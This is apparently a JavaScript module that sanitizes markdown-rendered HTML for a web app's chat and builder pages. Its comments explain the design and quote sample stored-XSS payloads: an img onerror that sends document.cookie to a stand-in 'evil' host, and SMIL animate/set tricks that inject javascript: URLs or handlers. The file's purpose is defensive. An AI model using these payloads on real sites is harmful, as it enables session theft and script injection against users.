/* =====================================================================
 * markdown_safe.js — the ONE markdown→HTML sanitizer in the web app.
 *
 * `window.AgnesMarkdown.render(text, decorate, parseOptions) -> string` parses
 * `text` with `marked` (handing it `parseOptions`, e.g. chat's answer
 * renderer that draws an ```svg fence as its chart) into an inert <template>,
 * strips what the sanitizer below strips, calls `decorate(fragment)` when a
 * function is given, and serializes. Whatever the options make marked emit
 * is sanitized like any other markup.
 * `window.AgnesMarkdown.isSafeUrl(url) -> boolean` is the same URL-scheme
 * allowlist, for a caller that builds a link element itself.
 *
 * Invariant (ADR-PV-1): no page parses markdown into innerHTML by any other
 * path. `/chat` (`renderMarkdownSafe` in chat.js) and every builder page
 * that loads builder_shell.js render through this file; a second copy of
 * the sanitizer is exactly the drift this module exists to end, and
 * tests/test_markdown_safe_shared.py fails one.
 *
 * LOADING
 * -------
 * A classic script, after vendor/marked.min.js and before anything that
 * renders: builder pages load classic scripts synchronously ahead of their
 * inline script, and chat.js (an ES module) runs after every classic
 * script. A missing `marked` throws here, at load — never a silent
 * fallback to escaped text, which would ship raw markdown to the reader.
 * ===================================================================== */
(function () {
  "use strict";

  if (typeof window.marked === "undefined" || typeof window.marked.parse !== "function") {
    throw new Error("markdown_safe.js: window.marked is not loaded — include vendor/marked.min.js before this script");
  }

  // --- Safe Markdown rendering (security audit F3) ------------------------
  // `marked` passes raw HTML straight through and ships no sanitizer, and the
  // dashboard CSP does not restrict inline event handlers, so `marked.parse(x)`
  // assigned to innerHTML is a stored-XSS sink: a chat message body like
  //   ![x](x) <img src=x onerror=fetch('//evil/'+document.cookie)>
  // authored by a co-presence peer executes in the victim's authenticated
  // session. Route EVERY marked.parse()->innerHTML through render(), which
  // parses into an inert <template> (images don't fetch, handlers don't fire
  // there), strips dangerous elements/attributes + unsafe URL schemes, and
  // only then returns HTML for insertion. Never assign marked.parse() output
  // to innerHTML directly again.
  const _SAFE_URL_SCHEME_RE = /^(?:https?:|mailto:|tel:|#|\/|\.\/|\.\.\/|[^:]*$)/i;
  // SMIL animation elements defeat the two checks below by deferring them to
  // runtime: both operate on the attributes an element HAS, and SMIL sets an
  // attribute it does not have. Measured against this sanitizer, all three of
  // these survive it completely intact:
  //   <a href="#x"><animate attributeName="href" values="javascript:…"></a>
  //   <a><animate attributeName="xlink:href" to="javascript:…"></a>
  //   <set attributeName="onload" to="…">
  // The scheme allowlist never sees the first two — `values`/`to` are not
  // URL-bearing attribute NAMES — and the `on*` strip never sees the third,
  // because there the handler name is an attribute VALUE. `foreignObject` is
  // HTML-in-SVG; its `<script>` and `on*` payloads are removed today, but it is
  // the standard container in these chains and has no legitimate use in a chat
  // message. None of this is reachable by an honest chart: measured on real
  // matplotlib output, a figure contains zero SMIL elements and no
  // foreignObject, so blocking them costs the chart channel nothing.
  //
  // This predates the chart work — <svg> was always allowed through — but that
  // work makes inline SVG a routine, actively-instructed output shape, and the
  // threat model is not matplotlib: a co-presence peer's message renders through
  // this same path (see the header note above), and no prompt rule binds them.
  const _DANGEROUS_TAGS = new Set([
    "script", "iframe", "object", "embed", "link", "meta",
    "style", "base", "form", "frame", "frameset", "template",
    "animate", "animatetransform", "animatemotion", "set", "foreignobject",
  ]);

  const _NAVIGATION_TAGS = new Set(["a", "area"]);
  const _NON_FRAGMENT_CSS_URL_RE = /url\s*\((?!\s*['"]?\s*#)/i;
  const _CSS_LOADING_FN_RE = /(?:^|[^a-z0-9_-])(?:-webkit-)?(?:image-set|image|cross-fade|src)\s*\(/i;
  const _TEXT_ATTRS = new Set(["alt", "title"]);

  function _referencesElsewhere(value) {
    return (
      _NON_FRAGMENT_CSS_URL_RE.test(value) ||
      _CSS_LOADING_FN_RE.test(value) ||
      (value.includes("\\") && value.includes("("))
    );
  }

  function _isOffOrigin(value) {
    try {
      return new URL(value, window.location.href).origin !== window.location.origin;
    } catch (_) {
      return true;
    }
  }

  function _loadsFrom(el, name) {
    if (name === "poster" || name === "background") return true;
    if (name === "src") return true;
    return !_NAVIGATION_TAGS.has(el.tagName.toLowerCase());
  }

  function _sanitizeFragment(root) {
    root.querySelectorAll("*").forEach((el) => {
      if (_DANGEROUS_TAGS.has(el.tagName.toLowerCase())) {
        el.remove();
        return;
      }
      for (const attr of Array.from(el.attributes)) {
        const name = attr.name.toLowerCase();
        const value = attr.value || "";
        // Drop all inline event handlers (onerror=, onload=, onclick=, …).
        if (name.startsWith("on")) {
          el.removeAttribute(attr.name);
          continue;
        }
        // Constrain URL-bearing attributes to safe schemes; kill srcset entirely.
        if (name === "href" || name === "src" || name === "xlink:href") {
          if (!_SAFE_URL_SCHEME_RE.test(value.trim())) el.removeAttribute(attr.name);
          else if (_loadsFrom(el, name) && _isOffOrigin(value.trim())) el.removeAttribute(attr.name);
        } else if ((name === "poster" || name === "background") && _isOffOrigin(value.trim())) {
          el.removeAttribute(attr.name);
        } else if (name === "srcset" || name === "ping" || name === "xml:base" || name === "attributionsrc") {
          el.removeAttribute(attr.name);
        } else if (name === "style" && (/url\s*\(|expression|javascript:|\\/i.test(value) || _CSS_LOADING_FN_RE.test(value))) {
          el.removeAttribute(attr.name);
        } else if (!_TEXT_ATTRS.has(name) && _referencesElsewhere(value)) {
          el.removeAttribute(attr.name);
        }
      }
    });
    return root;
  }

  function render(text, decorate, parseOptions) {
    const tpl = document.createElement("template");
    // Parsing into a <template> is inert: no network fetches, no handler firing.
    tpl.innerHTML = window.marked.parse(text || "", parseOptions);
    _sanitizeFragment(tpl.content);
    // AFTER the sanitizer on purpose: a decorator (chat's icon pass, see
    // chat_icons.js) builds its nodes itself from allowlisted input, so it
    // can add nothing the sanitizer would need to see — while running it
    // earlier would let the sanitizer's attribute walk touch nodes the
    // decorator just vouched for.
    if (typeof decorate === "function") decorate(tpl.content);
    return tpl.innerHTML;
  }

  function isSafeUrl(url) {
    return _SAFE_URL_SCHEME_RE.test(String(url).trim());
  }

  window.AgnesMarkdown = Object.freeze({ render, isSafeUrl });
})();
